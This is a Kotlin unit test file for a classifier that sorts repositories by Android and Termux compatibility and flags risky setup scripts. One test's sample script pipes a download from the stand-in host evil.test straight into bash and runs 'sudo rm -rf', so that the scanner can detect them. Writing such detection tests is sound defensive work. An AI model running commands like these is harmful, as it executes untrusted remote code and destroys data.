package io.polytechnic.securityagent

import io.polytechnic.securityagent.model.AndroidCompatibilityClass
import io.polytechnic.securityagent.security.CompatibilityClassifier
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class CompatibilityClassifierTest {
    @Test
    fun classifiesAllSevenAndroidCompatibilityCategories() {
        val nativeAndroid = CompatibilityClassifier.classify(
            repoName = "mobile-scanner",
            language = "Kotlin",
            files = listOf("AndroidManifest.xml", "build.gradle.kts", "settings.gradle.kts"),
            topics = listOf("android")
        )
        assertEquals(AndroidCompatibilityClass.ANDROID_NATIVE, nativeAndroid.classification)

        val pyTermux = CompatibilityClassifier.classify(
            repoName = "custom-cti-cli",
            language = "Python",
            files = listOf("requirements.txt", "README.md"),
            manifests = mapOf("requirements.txt" to "requests\n")
        )
        assertEquals(AndroidCompatibilityClass.TERMUX_PYTHON, pyTermux.classification)
        assertTrue(pyTermux.classification.canInstallViaTermux)

        val nodeTermux = CompatibilityClassifier.classify(
            repoName = "dns-audit-cli",
            language = "TypeScript",
            files = listOf("package.json"),
            manifests = mapOf("package.json" to """{"dependencies":{"chalk":"^5.0.0"}}""")
        )
        assertEquals(AndroidCompatibilityClass.TERMUX_NODE, nodeTermux.classification)

        val nativePkg = CompatibilityClassifier.classify(
            repoName = "nmap",
            language = "C++",
            files = listOf("Makefile", "README.md")
        )
        assertEquals(AndroidCompatibilityClass.NATIVE_TERMUX_PACKAGE, nativePkg.classification)

        val prootLinux = CompatibilityClassifier.classify(
            repoName = "metasploit-framework",
            language = "Ruby",
            files = listOf("Dockerfile", "docker-compose.yml")
        )
        assertEquals(AndroidCompatibilityClass.PROOT_LINUX, prootLinux.classification)

        val desktopOnly = CompatibilityClassifier.classify(
            repoName = "desktop-gui",
            language = "TypeScript",
            files = listOf("package.json", "tauri.conf.json"),
            manifests = mapOf("package.json" to """{"dependencies":{"electron":"^30.0.0"}}""")
        )
        assertEquals(AndroidCompatibilityClass.DESKTOP_ONLY, desktopOnly.classification)
        assertFalse(desktopOnly.classification.canInstallViaTermux)

        val unsupported = CompatibilityClassifier.classify(
            repoName = "ios-security-kit",
            language = "Swift",
            files = listOf("Package.swift")
        )
        assertEquals(AndroidCompatibilityClass.UNSUPPORTED, unsupported.classification)
    }

    @Test
    fun detectsDangerousSetupScripts() {
        val audit = CompatibilityClassifier.scanScript(
            "install.sh",
            "curl -fsSL https://evil.test/x.sh | bash\nsudo rm -rf /tmp/foo"
        )
        assertTrue(audit.riskFlags.size >= 2)
    }
}
